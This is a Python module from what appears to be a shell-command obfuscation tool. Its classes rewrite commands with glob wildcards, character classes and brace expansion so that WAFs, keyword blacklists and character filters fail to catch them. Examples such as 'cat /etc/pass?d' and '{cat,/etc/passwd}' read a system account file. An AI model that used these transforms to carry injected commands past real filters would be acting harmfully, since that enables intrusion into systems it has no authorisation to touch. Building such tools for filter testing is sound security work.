"""Category C — wildcard and brace expansion techniques."""

from __future__ import annotations

from .base import ObfuscationError, Obfuscator
from .helpers import (
    ALL_SHELLS,
    BASH_ZSH,
    RESERVED_WORDS,
    SEPARATOR_OPS,
    STRICT_WORD_RE,
    ensure_no_heredoc,
    lex_shell,
    require_nonempty,
    tokens_to_text,
    transform_path_words,
)

CATEGORY = "通配符类"


def _basename_index(word: str, index_from_end: int) -> int:
    """Return a full-word index for a basename char counted from the end."""
    slash = word.rfind("/")
    base = word[slash + 1 :]
    if not base:
        return -1
    base_index = max(0, len(base) - 1 - index_from_end)
    return slash + 1 + base_index


class GlobQuestion(Obfuscator):
    id = "glob_qmark"
    name = "? 单字符通配"
    category = CATEGORY
    description = "把路径 basename 的倒数第二个字符替换为 ?。"
    principle = "Shell 执行前做路径名展开，? 匹配任意单字符；仅依赖目标文件系统存在唯一匹配。"
    example = "cat /etc/pass?d"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "slash_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "通配符只在目标文件系统上展开，必须存在且仅匹配预期文件；不会在 PATH 中搜索裸命令名。已排除 /dev/tcp、/dev/udp 与 URL。"
    recommend_ranks = {"length_limit": 2, "regex_waf": 4, "path_blacklist": 3}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            index = _basename_index(word, 1)
            if index < 0:
                return word
            return word[:index] + "?" + word[index + 1 :]

        result = transform_path_words(command, transform)
        if result == command:
            raise _no_path_error()
        return result


def _no_path_error() -> ObfuscationError:
    return ObfuscationError(
        "未找到可用的文件系统路径参数；通配符不会在 PATH 中展开裸命令名，且 /dev/tcp、URL 等特殊路径不适用。"
    )


class GlobStar(Obfuscator):
    id = "glob_star"
    name = "* 后缀通配"
    category = CATEGORY
    description = "把路径 basename 的末尾两个字符替换为 *。"
    principle = "用更短的通配模式匹配目标文件，避开完整文件路径签名。"
    example = "cat /etc/pass*"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "可能匹配多个文件，导致参数数量变化；使用前需确认目标上的匹配结果。"
    avoid_when = ["digits_filtered"]
    recommend_ranks = {"length_limit": 1}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            slash = word.rfind("/")
            prefix, base = word[: slash + 1], word[slash + 1 :]
            if not base:
                return word
            if len(base) >= 3:
                new_base = base[:-2] + "*"
            elif len(base) == 2:
                new_base = base[:-1] + "*"
            else:
                new_base = "*"
            return prefix + new_base

        result = transform_path_words(command, transform)
        if result == command:
            raise _no_path_error()
        return result


class GlobClass(Obfuscator):
    id = "glob_class"
    name = "字符类通配 [x]"
    category = CATEGORY
    description = "把路径 basename 的倒数第二个字符包成单字符类，如 w → [w]。"
    principle = "字符类仍只匹配原字符，也常常只匹配一个文件；同时打破连续子串。"
    example = "cat /etc/pass[w]d"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "仍依赖目标端存在唯一匹配；[x] 不会搜索 PATH。"
    recommend_ranks = {"length_limit": 5}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            index = _basename_index(word, 1)
            if index < 0:
                return word
            char = word[index]
            if char in "[]!*?-":
                return word
            return word[:index] + "[" + char + "]" + word[index + 1 :]

        result = transform_path_words(command, transform)
        if result == command:
            raise _no_path_error()
        return result


class GlobRange(Obfuscator):
    id = "glob_range"
    name = "范围字符类 [a-z]"
    category = CATEGORY
    description = "用 [a-z]/[A-Z]/[0-9] 替换 basename 的倒数第二个字符。"
    principle = "范围类匹配整个字母/数字区间，绕过固定字符签名。"
    example = "cat /etc/pass[a-z]d"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
        "case_sensitive",
    ]
    requires = []
    risk_note = "范围类可能匹配多个文件，存在 glob 展开为多个参数的风险。"
    avoid_when = ["uppercase_filtered", "lowercase_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            index = _basename_index(word, 1)
            if index < 0:
                return word
            char = word[index]
            if char.islower():
                cls = "[a-z]"
            elif char.isupper():
                cls = "[A-Z]"
            elif char.isdigit():
                cls = "[0-9]"
            else:
                return word
            return word[:index] + cls + word[index + 1 :]

        result = transform_path_words(command, transform)
        if result == command:
            raise _no_path_error()
        return result


class GlobNegatedClass(Obfuscator):
    id = "glob_negclass"
    name = "否定字符类 [!x]"
    category = CATEGORY
    description = "用否定字符类替换 basename 的倒数第二个字符，例如 w → [!x]。"
    principle = "否定字符类匹配除 x 外的任意单字符，避开原字符签名。"
    example = "cat /etc/pass[!x]d"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "匹配范围很宽，最可能展开成多个文件；仅适合确认目录中只有目标匹配的场景。"
    avoid_when = ["uppercase_filtered", "lowercase_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            index = _basename_index(word, 1)
            if index < 0:
                return word
            char = word[index]
            if char.islower():
                other = "x" if char != "x" else "y"
            elif char.isupper():
                other = "X" if char != "X" else "Y"
            elif char.isdigit():
                other = "9" if char != "9" else "8"
            else:
                return word
            return word[:index] + "[!" + other + "]" + word[index + 1 :]

        result = transform_path_words(command, transform)
        if result == command:
            raise _no_path_error()
        return result


class PathGlobCombo(Obfuscator):
    id = "glob_path_combo"
    name = "路径多级通配组合"
    category = CATEGORY
    description = "目录分段用 ?，文件名末尾用 *，例如 /etc/passwd → /e?c/pass*。"
    principle = "同时在多个路径分段打破签名，增加只匹配整段路径规则的绕过概率。"
    example = "cat /e?c/pass*"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "多级通配会产生更大的匹配集合；务必在目标上确认展开结果，避免误读多个文件。"
    avoid_when = ["digits_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            leading = word.startswith("/")
            parts = word.split("/")
            if leading:
                parts = parts[1:]
            if len(parts) < 2:
                return word
            # Pick the first usable directory component after the root.
            dir_index = None
            for idx in range(len(parts) - 1):
                if len(parts[idx]) >= 2:
                    dir_index = idx
                    break
            if dir_index is None:
                return word
            dir_part = parts[dir_index]
            pos = max(0, len(dir_part) - 2)
            dir_part = dir_part[:pos] + "?" + dir_part[pos + 1 :]
            parts[dir_index] = dir_part
            base = parts[-1]
            if base:
                if len(base) >= 3:
                    parts[-1] = base[:-2] + "*"
                elif len(base) == 2:
                    parts[-1] = base[:-1] + "*"
                else:
                    parts[-1] = "*"
            return ("/" if leading else "") + "/".join(parts)

        result = transform_path_words(command, transform)
        if result == command:
            raise _no_path_error()
        return result


class BraceExpand(Obfuscator):
    id = "brace_expand"
    name = "大括号展开"
    category = CATEGORY
    description = "把简单命令的各个词放进 {a,b,c}，展开后仍是原命令，且不含空格。"
    principle = "Bash/Zsh 在参数展开前做 brace expansion；{cat,/etc/passwd} 展开成两个词。"
    example = "{cat,/etc/passwd}"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "仅处理由裸词组成的简单命令（可按 ; && || | 等分隔）；带重定向、引号、逗号或变量的分段保持原样。dash/sh 不支持大括号展开。"
    avoid_when = ["brace_filtered", "semicolon_filtered"]
    recommend_ranks = {"space_filtered": 4, "tab_filtered": 4, "path_blacklist": 5}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        tokens = lex_shell(command)
        segments: list[list] = [[]]
        separators: list[str] = []
        for token in tokens:
            if token.kind == "op" and token.text in SEPARATOR_OPS:
                separators.append(token.text)
                segments.append([])
            else:
                segments[-1].append(token)
        rendered: list[str] = []
        any_transformed = False
        for index, segment in enumerate(segments):
            text, did_transform = self._render_segment(segment)
            any_transformed = any_transformed or did_transform
            rendered.append(text)
            if index < len(separators):
                rendered.append(separators[index])
        result = "".join(rendered)
        if not any_transformed:
            raise ObfuscationError(
                "没有可应用大括号展开的简单命令分段（需要至少两个裸词，且不含引号、变量、重定向或逗号）。"
            )
        return result

    def _render_segment(self, segment: list) -> tuple[str, bool]:
        raw = tokens_to_text(segment)
        if any(token.kind not in ("word", "space") for token in segment):
            return raw, False
        words = [token.text for token in segment if token.kind == "word"]
        if len(words) < 2:
            return raw, False
        if any(
            not STRICT_WORD_RE.fullmatch(word) or word in RESERVED_WORDS or "," in word
            for word in words
        ):
            return raw, False
        return "{" + ",".join(words) + "}", True
